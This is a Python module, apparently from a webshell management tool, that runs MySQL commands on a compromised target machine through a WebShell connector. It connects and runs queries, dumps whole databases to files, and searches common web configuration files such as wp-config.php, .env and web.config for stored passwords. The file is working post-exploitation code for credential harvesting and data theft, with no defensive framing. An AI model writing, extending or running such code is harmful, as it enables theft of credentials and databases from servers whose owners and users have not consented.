"""database.py - 数据库连接与操作

通过 WebShell 在目标机上执行数据库命令。
支持：
  - MySQL 连接与查询（命令行 mysql 客户端）
  - 读取常见配置中的数据库凭据（config.php / web.config 等）
"""
from __future__ import annotations

from typing import Dict, List, Optional

from .connector import ShellConnector


class DatabaseClient:
    """经 WebShell 操作目标数据库。"""

    def __init__(self, shell: ShellConnector):
        self.shell = shell

    def mysql_connect(self, host: str, user: str, password: str, db: str = "") -> str:
        """建立 MySQL 连接测试。"""
        cmd = f'mysql -h{host} -u{user} -p{password}'
        if db:
            cmd += f' {db}'
        cmd += ' -e "SELECT VERSION();" 2>&1'
        return self.shell.command(cmd)

    def mysql_query(self, host: str, user: str, password: str, sql: str,
                    db: str = "") -> str:
        """执行 SQL 查询。"""
        cmd = f'mysql -h{host} -u{user} -p{password}'
        if db:
            cmd += f' {db}'
        # SQL 需转义引号
        escaped = sql.replace('"', '\\"')
        cmd += f' -e "{escaped}" 2>&1'
        return self.shell.command(cmd)

    def mysql_dump(self, host: str, user: str, password: str, db: str,
                   out_path: str) -> str:
        """导出数据库。"""
        cmd = f'mysqldump -h{host} -u{user} -p{password} {db} > "{out_path}" 2>&1'
        return self.shell.command(cmd)

    def find_credentials(self, search_dirs: Optional[List[str]] = None) -> List[str]:
        """在常见位置搜索数据库凭据。"""
        dirs = search_dirs or [".", "www", "wwwroot", "htdocs", "/var/www",
                               "/var/www/html", "C:/inetpub", "C:/xampp/htdocs"]
        patterns = ["config.php", "config.inc.php", "database.php", "db.php",
                    "wp-config.php", "web.config", "application.properties",
                    ".env", "config.yml", "settings.py"]
        hits = []
        for d in dirs:
            for p in patterns:
                out = self.shell.read_file(f"{d}/{p}")
                if "password" in out.lower() or "pwd" in out.lower() or "pass" in out.lower():
                    hits.append(f"{d}/{p}")
        return hits
